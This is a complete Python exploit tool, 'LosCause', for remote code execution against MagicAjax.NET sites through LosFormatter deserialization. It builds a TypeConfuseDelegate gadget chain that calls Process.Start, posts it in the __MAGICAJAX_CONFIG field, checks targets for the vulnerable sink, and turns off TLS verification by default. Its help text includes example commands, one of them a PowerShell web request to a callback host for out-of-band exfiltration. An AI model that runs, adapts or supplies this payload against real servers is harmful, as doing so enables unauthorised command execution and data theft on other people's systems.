#!/usr/bin/env python3

import sys
import struct
import base64
import urllib.request
import urllib.parse
import urllib.error
import argparse
import json
import time
from colorama import init, Fore, Style

init(autoreset=False)

BOLD  = Style.BRIGHT
DIM   = Style.DIM
RESET = Style.RESET_ALL
_DATA_PAD  = " " * 4
_JSON_MODE = False

USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/131.0.0.0 Safari/537.36"
)

def _br():
    if not _JSON_MODE:
        print()

def _log(tag, tag_color, label, msg, val=None):
    if _JSON_MODE:
        return
    tg = tag_color + BOLD + tag + RESET
    lb = tag_color + BOLD + label + RESET
    body = (BOLD + str(msg) + RESET + f"  {DIM}::{RESET}  " + str(val)
            if val is not None else str(msg))
    print(f"  {tg} {lb}  {body}")

def log_info(msg, val=None):   _log("[>]", Fore.GREEN,         "INFO ", msg, val)
def log_stage(msg, val=None):  _br(); _log("[#]", Fore.LIGHTRED_EX, "STAGE", msg, val)
def log_start(msg, val=None):  _log("[*]", Fore.YELLOW,        "START", msg, val)
def log_ok(msg, val=None):     _log("[+]", Fore.GREEN,         "OK   ", msg, val)
def log_fail(msg, val=None):   _log("[!]", Fore.RED,           "FAIL ", msg, val)
def log_warn(msg, val=None):   _log("[~]", Fore.YELLOW,        "WARN ", msg, val)

def log_data(rows):
    if _JSON_MODE or not rows:
        return
    w = max(len(k) for k, _ in rows) if rows else 0
    for key, val in rows:
        print(f"  {_DATA_PAD}{DIM}{key.ljust(w)}{RESET}  {DIM}::{RESET}  "
              f"{Fore.YELLOW + BOLD + str(val) + RESET}")

def _ascii_art(text, color):
    try:
        import pyfiglet
        for font in ("shadow", "big", "slant", "standard"):
            try:
                art = pyfiglet.figlet_format(text, font=font)
                if art.strip():
                    lines = [l for l in art.splitlines() if l.strip()]
                    return "\n".join(color + l + RESET for l in lines)
            except Exception:
                continue
    except ImportError:
        pass
    return color + "  " + text + RESET

def banner():
    if _JSON_MODE:
        return
    art = _ascii_art("LosCause", Fore.LIGHTRED_EX + BOLD)
    print()
    print(art)
    print(f"  {Fore.RED}--| {RESET}"
          + Fore.YELLOW + BOLD + "CVE-PENDING" + RESET
          + "  " + Fore.WHITE + "MagicAjax.NET LosFormatter RCE" + RESET)
    print()

class LPEncoder:
    @staticmethod
    def encode_lp(s):
        b = s.encode('utf-8')
        out = bytearray()
        n = len(b)
        while True:
            x = n & 0x7f
            n >>= 7
            if n:
                out.append(x | 0x80)
            else:
                out.append(x)
                break
        return bytes(out) + b

class BinaryWriter:
    def __init__(self):
        self.buf = bytearray()

    def u8(self, v):
        self.buf.append(v & 0xff)

    def i32(self, v):
        self.buf += struct.pack('<i', v)

    def string(self, x):
        self.buf += LPEncoder.encode_lp(x)

    def raw(self, x):
        self.buf += x

    def get_bytes(self):
        return bytes(self.buf)

class NRBFPayloadBuilder:
    FUNC_TYPE = ('System.Func`3[[System.String],[System.String],'
                 '[System.Diagnostics.Process,System,Version=4.0.0.0,Culture=neutral,PublicKeyToken=b77a5c561934e089]]')
    COMPARISON_TYPE = 'System.Comparison`1[[System.String]]'
    DE_MEMBERS = ['type', 'assembly', 'target', 'targetTypeAssembly', 'targetTypeName', 'methodName', 'delegateEntry']
    DE_TYPES = [1, 1, 1, 1, 1, 1, 1]

    @staticmethod
    def _header(w, root_id=1):
        w.u8(0)
        w.i32(root_id)
        w.i32(-1)
        w.i32(1)
        w.i32(0)

    @staticmethod
    def _library(w, id_, name):
        w.u8(12)
        w.i32(id_)
        w.string(name)

    @staticmethod
    def _objstr(w, oid, val):
        w.u8(6)
        w.i32(oid)
        w.string(val)

    @staticmethod
    def _mref(w, idref):
        w.u8(9)
        w.i32(idref)

    @staticmethod
    def _onull(w):
        w.u8(10)

    @staticmethod
    def _message_end(w):
        w.u8(11)

    @staticmethod
    def _owmt(w, oid, name, members, tenums, tinfos, assemid=0):
        w.u8(5 if assemid else 4)
        w.i32(oid)
        w.string(name)
        w.i32(len(members))
        for m in members:
            w.string(m)
        for t in tenums:
            w.u8(t)
        for t, ti in zip(tenums, tinfos):
            if t == 0:
                w.u8(ti)
            elif t == 3:
                w.string(ti)
            elif t == 4:
                w.string(ti)
                w.i32(0)
        if assemid:
            w.i32(assemid)

    @staticmethod
    def _arr_single_string(w, oid, length):
        w.u8(17)
        w.i32(oid)
        w.i32(length)

    @classmethod
    def build(cls, cmd_args, cmd_file):
        w = BinaryWriter()
        cls._header(w, 1)
        cls._library(w, 2, 'System')

        cls._owmt(w, 1, 'System.Collections.Generic.SortedSet`1[[System.String,mscorlib]]',
                  ['Count', 'Comparer', 'Version', 'Items'], [0, 1, 0, 1], [8, None, 8, None], assemid=2)
        w.i32(2)
        cls._mref(w, 3)
        w.i32(0)
        cls._mref(w, 4)

        cls._owmt(w, 3, 'System.Collections.Generic.ComparisonComparer`1[[System.String]]',
                  ['_comparison'], [1], [None])
        cls._mref(w, 5)

        cls._arr_single_string(w, 4, 2)
        cls._objstr(w, 6, cmd_args)
        cls._objstr(w, 7, cmd_file)

        cls._owmt(w, 5, 'System.DelegateSerializationHolder', ['Delegate'], [1], [None])
        cls._mref(w, 8)

        cls._owmt(w, 8, 'System.DelegateSerializationHolder+DelegateEntry',
                  cls.DE_MEMBERS, cls.DE_TYPES, [None]*7)
        cls._objstr(w, 11, cls.FUNC_TYPE)
        cls._objstr(w, 12, 'mscorlib')
        cls._onull(w)
        cls._objstr(w, 13, 'System,Version=4.0.0.0,Culture=neutral,PublicKeyToken=b77a5c561934e089')
        cls._objstr(w, 14, 'System.Diagnostics.Process')
        cls._objstr(w, 15, 'Start')
        cls._mref(w, 16)

        cls._owmt(w, 16, 'System.DelegateSerializationHolder+DelegateEntry',
                  cls.DE_MEMBERS, cls.DE_TYPES, [None]*7)
        cls._objstr(w, 21, cls.COMPARISON_TYPE)
        cls._objstr(w, 22, 'mscorlib')
        cls._onull(w)
        cls._objstr(w, 23, 'mscorlib')
        cls._objstr(w, 24, 'System.String')
        cls._objstr(w, 25, 'Compare')
        cls._onull(w)

        cls._message_end(w)
        return w.get_bytes()

    @staticmethod
    def los_encode(bf):
        out = bytearray(b'\xff\x01\x32')
        n = len(bf)
        while True:
            x = n & 0x7f
            n >>= 7
            if n:
                out.append(x | 0x80)
            else:
                out.append(x)
                break
        out += bf
        return base64.b64encode(bytes(out)).decode('ascii')

class MagicAjaxExploit:
    def __init__(self, target_url, timeout=15.0, user_agent=None, verify_tls=False, verbose=False):
        self.target_url = target_url
        self.timeout = timeout
        self.user_agent = user_agent or USER_AGENT
        self.verify_tls = verify_tls
        self.verbose = verbose
        self.results = {}

    def _build_payload(self, cmd_args, cmd_file):
        try:
            bf = NRBFPayloadBuilder.build(cmd_args, cmd_file)
            b64 = NRBFPayloadBuilder.los_encode(bf)
            return b64, len(bf), len(b64)
        except Exception as e:
            log_fail("Payload generation failed", str(e))
            return None, 0, 0

    def _post_config(self, b64_payload):
        try:
            body = urllib.parse.urlencode({'__MAGICAJAX_CONFIG': b64_payload}).encode()
            headers = {
                'Content-Type': 'application/x-www-form-urlencoded',
                'User-Agent': self.user_agent,
                'Referer': self.target_url,
                'Origin': self.target_url.rsplit('/', 1)[0]
            }

            if self.verbose:
                log_info("POST request", self.target_url)
                log_info("Payload size", f"{len(b64_payload)} B")

            req = urllib.request.Request(self.target_url, data=body, method='POST', headers=headers)

            if not self.verify_tls:
                import ssl
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                https_handler = urllib.request.HTTPSHandler(context=ctx)
                opener = urllib.request.build_opener(https_handler)
                urllib.request.install_opener(opener)

            t_start = time.time()
            try:
                with urllib.request.urlopen(req, timeout=self.timeout) as r:
                    status = r.status
                    resp_body = r.read()
            except urllib.error.HTTPError as e:
                status = e.code
                resp_body = e.read()
            except urllib.error.URLError as e:
                log_fail("Connection error", str(e.reason))
                return None, 0, None
            t_elapsed = time.time() - t_start

            if self.verbose:
                log_info("Response status", status)
                log_info("Response size", f"{len(resp_body)} B")
                if status >= 400:
                    log_warn("Error response body", resp_body[:256].decode('utf-8', errors='replace'))

            return status, len(resp_body), t_elapsed
        except Exception as e:
            log_fail("POST execution failed", str(e))
            return None, 0, None

    def _test_differential(self):
        log_stage("Testing differential deserialization sink")

        malformed_b64 = base64.b64encode(
            b'\xff\x01\x32\x04AAAA'
        ).decode('ascii')

        status, _, _ = self._post_config(malformed_b64)
        if status is None:
            log_fail("Differential test", "Could not connect to target")
            return False

        if status == 500:
            log_ok("Sink detected", f"Malformed config → HTTP {status}")
            return True
        elif status == 200:
            log_warn("Unexpected response", f"Malformed config → HTTP {status} (sink may still be present)")
            return False
        else:
            log_fail("Unexpected status", f"HTTP {status}")
            return False

    def exploit(self, cmd_args, cmd_file):
        log_stage("Building TypeConfuseDelegate payload")

        b64_payload, bf_len, b64_len = self._build_payload(cmd_args, cmd_file)
        if b64_payload is None:
            return False

        log_ok("Payload generated", f"BF: {bf_len} B, B64: {b64_len} B")

        log_stage("Sending malicious __MAGICAJAX_CONFIG")

        status, resp_len, elapsed = self._post_config(b64_payload)
        if status is None:
            log_fail("Exploit delivery", "Failed to send payload")
            return False

        log_ok("Payload sent", f"Status: HTTP {status}, Response: {resp_len} B, Time: {elapsed:.3f}s")

        if status == 500:
            log_ok("RCE likely executed", "HTTP 500 indicates gadget chain fired during deserialization")
            self.results['status'] = 'executed'
            self.results['http_status'] = status
            self.results['response_size'] = resp_len
            self.results['elapsed'] = elapsed
            return True
        elif status == 200:
            log_warn("Unexpected HTTP 200", "Command may still have executed; check OOB channel")
            self.results['status'] = 'unknown'
            self.results['http_status'] = status
            return False
        else:
            log_fail("Unexpected HTTP status", f"HTTP {status}")
            self.results['status'] = 'failed'
            self.results['http_status'] = status
            return False

def build_parser():
    parser = argparse.ArgumentParser(
        description='MagicAjax.NET LosFormatter TypeConfuseDelegate RCE exploit',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        add_help=False,
        epilog=(
            "EXAMPLES:\n"
            "  # Test for vulnerability\n"
            "  %(prog)s http://target/path/page.aspx --test-only\n\n"
            "  # Execute command\n"
            "  %(prog)s http://target/path/page.aspx --command \"cmd.exe /c whoami\" --verbose\n\n"
            "  # Out-of-band exfiltration\n"
            "  %(prog)s http://target/path/page.aspx \\\n"
            "    --command \"powershell.exe -c Invoke-WebRequest https://callback/output\" --verbose\n\n"
            "EXIT CODES:\n"
            "  0 — not vulnerable or no command executed\n"
            "  1 — RCE confirmed (HTTP 500 / gadget fired)\n"
            "  2 — error or unreachable target\n"
        )
    )

    pos = parser.add_argument_group('target')
    pos.add_argument('url', help='Target .aspx URL (e.g., http://target/path/page.aspx)')

    enum = parser.add_argument_group('exploitation')
    expl_group = enum.add_mutually_exclusive_group(required=True)
    expl_group.add_argument('--test-only', action='store_true', help='Only run differential sink test, do not exploit')
    expl_group.add_argument('--command', metavar='CMD', help='Command to execute (e.g., \"cmd.exe /c whoami\")')

    conn = parser.add_argument_group('connection')
    conn.add_argument('--timeout', type=float, default=15.0, help='Request timeout in seconds (default: 15.0)')
    conn.add_argument('--verify-tls', action='store_true', help='Verify TLS certificate (default: off)')
    conn.add_argument('--user-agent', default=USER_AGENT, help='HTTP User-Agent header')
    conn.add_argument('--verbose', action='store_true', help='Print raw requests and responses')

    out = parser.add_argument_group('output')
    out.add_argument('--output', metavar='FILE', help='Write JSON results to file')
    out.add_argument('--format', choices=['terminal', 'json'], default='terminal',
                     help='Output format (default: terminal)')
    out.add_argument('-h', '--help', action='store_true', help='Show this help message and exit')

    return parser

def main():
    global _JSON_MODE

    argv = sys.argv[1:]
    if '--format' in argv:
        idx = argv.index('--format')
        if idx + 1 < len(argv) and argv[idx + 1] == 'json':
            _JSON_MODE = True

    parser = build_parser()
    banner()

    if not argv or '-h' in argv or '--help' in argv:
        parser.print_help()
        sys.exit(0)

    args = parser.parse_args(argv)

    exploit = MagicAjaxExploit(
        target_url=args.url,
        timeout=args.timeout,
        user_agent=args.user_agent,
        verify_tls=args.verify_tls,
        verbose=args.verbose
    )

    log_start("Target", args.url)

    if args.test_only:
        log_data([("Mode", "Differential sink detection")])
    else:
        cmd_parts = args.command.split(None, 1)
        cmd_file = cmd_parts[0]
        cmd_args = cmd_parts[1] if len(cmd_parts) > 1 else ""
        log_data([
            ("Command", cmd_file),
            ("Arguments", cmd_args if cmd_args else "(none)"),
            ("Timeout", f"{args.timeout}s"),
        ])

    if args.test_only:
        if exploit._test_differential():
            if args.output:
                with open(args.output, 'w') as f:
                    json.dump({'status': 'vulnerable', 'sink': 'detected'}, f)
            sys.exit(1)
        else:
            if args.output:
                with open(args.output, 'w') as f:
                    json.dump({'status': 'not_vulnerable'}, f)
            sys.exit(0)

    if exploit._test_differential():
        if exploit.exploit(cmd_args, cmd_file):
            log_ok("EXPLOIT SUCCESS", "RCE likely executed on target")
            if args.output:
                with open(args.output, 'w') as f:
                    json.dump(exploit.results, f, indent=2)
            sys.exit(1)
        else:
            log_fail("EXPLOIT FAILED", "HTTP 200 or unexpected response")
            if args.output:
                with open(args.output, 'w') as f:
                    json.dump(exploit.results, f, indent=2)
            sys.exit(0)
    else:
        log_fail("EXPLOITATION FAILED", "Target sink not detected or unreachable")
        sys.exit(2)

if __name__ == '__main__':
    main()
